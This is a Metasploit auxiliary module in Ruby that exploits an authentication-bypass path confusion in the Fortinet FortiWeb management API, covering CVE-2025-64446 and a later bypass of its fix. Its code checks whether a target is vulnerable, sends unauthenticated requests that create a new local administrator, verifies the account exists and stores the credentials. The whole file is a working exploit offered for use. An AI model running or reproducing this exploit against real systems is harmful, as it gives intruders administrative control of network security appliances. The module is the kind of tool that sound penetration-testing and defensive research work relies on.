##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary

  include Msf::Exploit::Remote::HTTP::FortiWeb
  include Msf::Auxiliary::Report
  prepend Msf::Exploit::Remote::AutoCheck

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Fortinet FortiWeb create new local admin',
        'Description' => %q{
          This module exploits path confusion in the Fortinet FortiWeb management interface
          to create a local administrator. CVE-2025-64446 affects 8.0.0-8.0.1,
          7.6.0-7.6.4, 7.4.0-7.4.9, 7.2.0-7.2.11, and 7.0.0-7.0.11.
          CVE-2026-142383 bypasses the original fix and affects 8.0.2-8.0.5,
          7.6.5-7.6.9, 7.4.10-7.4.13, and 7.2.12. The latter vulnerability is
          fixed in 8.0.6, 7.6.10, 7.4.14, and 7.2.13. Unsupported 6.x firmware
          can also expose the original bypass. The check reads protected system
          information without creating an account.
        },
        'License' => MSF_LICENSE,
        'Author' => [
          'Defused', # PoC from honeypot
          'sfewer-r7', # MSF module
          'Gwendal Guegniaud', # CVE-2026-142383 discovery
          'Pouya Darabi', # CVE-2026-142383 public PoC
        ],
        'References' => [
          ['CVE', '2025-64446'],
          ['CVE', '2026-142383'],
          ['EDB', '52495'],
          ['EDB', '52502'],
          ['URL', 'https://x.com/defusedcyber/status/1975242250373517373'], # Original PoC posted online
          ['URL', 'https://github.com/watchtowrlabs/watchTowr-vs-Fortiweb-AuthBypass'], # PoC
          ['URL', 'https://www.pwndefend.com/2025/11/13/suspected-fortinet-zero-day-exploited-in-the-wild/'],
          ['URL', 'https://www.rapid7.com/blog/post/etr-critical-vulnerability-in-fortinet-fortiweb-exploited-in-the-wild/'],
          ['URL', 'https://www.fortiguard.com/psirt/FG-IR-25-910'], # Original vendor advisory
          ['URL', 'https://fortiguard.fortinet.com/psirt/FG-IR-26-280'], # CVE-2026-142383 vendor advisory
          ['URL', 'https://github.com/pouyadarabi/CVE-2026-142383']
        ],
        'DisclosureDate' => '2025-11-14',
        'DefaultOptions' => {
          'RPORT' => 443,
          'SSL' => true
        },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [],
          'SideEffects' => [IOC_IN_LOGS, CONFIG_CHANGES],
          'RelatedModules' => [
            'exploit/linux/http/fortinet_fortiweb_rce',
            'exploit/linux/http/fortinet_fortiweb_wvs_rce'
          ]
        }
      )
    )

    register_options([
      OptString.new('TARGETURI', [true, 'Base path', '/']),
      OptString.new('NEW_USERNAME', [true, 'Username to use when creating a new admin account', Faker::Internet.username]),
      OptString.new('NEW_PASSWORD', [true, 'Password to use when creating a new admin account', Rex::Text.rand_text_alpha(8)])
    ])

    register_advanced_options(
      [
        OptString.new('FORTIWEB_ACCESS_PROFILE', [ true, 'The access profile to use for the new admin account', FORTIWEB_DEFAULT_PROFILE ]),
        OptString.new('FORTIWEB_DOMAIN', [ true, 'The domain to use for the new admin account', FORTIWEB_DEFAULT_VDOM ]),
        OptString.new('FORTIWEB_DEFAULT_ADMIN_ACCOUNT', [ true, 'The default FortiWeb admin account name', FORTIWEB_DEFAULT_ADMIN ])
      ]
    )
  end

  def check
    control = fortiweb_api_request(FORTIWEB_STATUS_PATH, bypass: false)
    return Exploit::CheckCode::Unknown('The normal system status request did not respond') unless control
    if control.code == 423 || fortiweb_api_error_code(control) == -20010
      return Exploit::CheckCode::Unknown('The FortiWeb VM license prevents access to the management API')
    end
    unless [401, 403].include?(control.code)
      return Exploit::CheckCode::Unknown("The normal system status request returned HTTP #{control.code}; unauthenticated denial was not established")
    end

    res = auth_bypass_request(FORTIWEB_STATUS_PATH)
    return Exploit::CheckCode::Unknown('The path confusion request did not respond') unless res
    if res.code == 423 || fortiweb_api_error_code(res) == -20010
      return Exploit::CheckCode::Unknown('The FortiWeb VM license prevents testing the authentication bypass')
    end
    if [401, 403].include?(res.code)
      return Exploit::CheckCode::Safe("The path confusion request was denied (HTTP #{res.code})")
    end

    version = fortiweb_version(res)
    return Exploit::CheckCode::Unknown("The path confusion response did not identify FortiWeb (HTTP #{res.code})") unless version

    cve = fortiweb_auth_bypass_cve(version)
    report_auth_bypass(version)
    Exploit::CheckCode::Vulnerable("Authentication bypass returned protected system information from FortiWeb #{version}#{" (#{cve})" if cve}")
  rescue Rex::ConnectionError, ::Timeout::Error, ::OpenSSL::SSL::SSLError => e
    elog('FortiWeb authentication bypass check failed', error: e)
    Exploit::CheckCode::Unknown("The authentication bypass check failed: #{e.message}")
  end

  def run
    username = datastore['NEW_USERNAME']
    password = datastore['NEW_PASSWORD']
    if admin_records.any? { |record| record['name'] == username }
      fail_with(Msf::Exploit::Failure::BadConfig, 'NEW_USERNAME already exists; select a different administrator name')
    end

    request_data = fortiweb_admin_data(
      username: username,
      password: password,
      access_profile: datastore['FORTIWEB_ACCESS_PROFILE'],
      vdom: datastore['FORTIWEB_DOMAIN']
    )
    validate_api_response(post_auth_bypass_request(request_data), 'Creating the administrator')

    unless admin_records.any? { |record| record['name'] == username }
      fail_with(Msf::Exploit::Failure::UnexpectedReply, 'The new administrator was not present in the CMDB response')
    end

    store_credentials(username, password, Metasploit::Model::Login::Status::UNTRIED, proof: 'Administrator creation verified through the FortiWeb CMDB API')
    report_auth_bypass(fortiweb_version(auth_bypass_request(FORTIWEB_STATUS_PATH)))
    print_good("New admin account successfully created: #{username}:#{password}")
    print_good("Login via #{full_uri(normalize_uri(target_uri.path, 'login'))}")
  end

  def post_auth_bypass_request(request_data)
    auth_bypass_request(FORTIWEB_ADMIN_PATH, method: 'POST', data: request_data)
  end

  def auth_bypass_request(endpoint, method: 'GET', data: nil)
    fortiweb_api_request(
      endpoint,
      method: method,
      username: datastore['FORTIWEB_DEFAULT_ADMIN_ACCOUNT'],
      access_profile: datastore['FORTIWEB_ACCESS_PROFILE'],
      vdom: datastore['FORTIWEB_DOMAIN'],
      data: data
    )
  end

  def validate_api_response(res, operation)
    fail_with(Msf::Exploit::Failure::Unreachable, "#{operation} failed: no response") unless res
    error_code = fortiweb_api_error_code(res)
    if res.code == 423 || error_code == -20010
      fail_with(Msf::Exploit::Failure::NoAccess, "#{operation} failed: the FortiWeb VM license prevents management API access")
    end
    if [401, 403].include?(res.code)
      fail_with(Msf::Exploit::Failure::NotVulnerable, "#{operation} failed: the authentication bypass was denied (HTTP #{res.code})")
    end
    unless res.code == 200 && (error_code.nil? || error_code == 0)
      fail_with(Msf::Exploit::Failure::UnexpectedReply, "#{operation} failed: HTTP #{res.code}#{", API error #{error_code}" if error_code}")
    end

    res
  end

  def admin_records
    res = validate_api_response(auth_bypass_request(FORTIWEB_ADMIN_PATH), 'Reading administrators')
    records = fortiweb_admin_records(res)
    fail_with(Msf::Exploit::Failure::UnexpectedReply, 'Reading administrators failed: the CMDB response did not contain administrator records') unless records

    records
  end

  def report_auth_bypass(version)
    cve = fortiweb_auth_bypass_cve(version)
    report_service(host: rhost, port: rport, proto: 'tcp', name: ssl ? 'https' : 'http', info: "Fortinet FortiWeb#{" #{version}" if version}")
    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'Fortinet FortiWeb management API authentication bypass',
      refs: cve ? [cve] : [],
      info: "An unauthenticated path confusion request accessed the protected FortiWeb API#{" on version #{version}" if version}"
    )
  end

  def store_credentials(username, password, login_status, proof: nil)
    service_data = {
      address: datastore['RHOST'],
      port: datastore['RPORT'],
      service_name: ssl ? 'https' : 'http',
      protocol: 'tcp',
      workspace_id: myworkspace_id
    }

    credential_data = {
      origin_type: :service,
      module_fullname: fullname,
      username: username,
      private_data: password,
      private_type: :password
    }.merge(service_data)

    credential_core = create_credential(credential_data)

    login_data = {
      core: credential_core,
      last_attempted_at: DateTime.now,
      status: login_status,
      proof: proof
    }.merge(service_data)

    create_credential_login(login_data)
  end
end
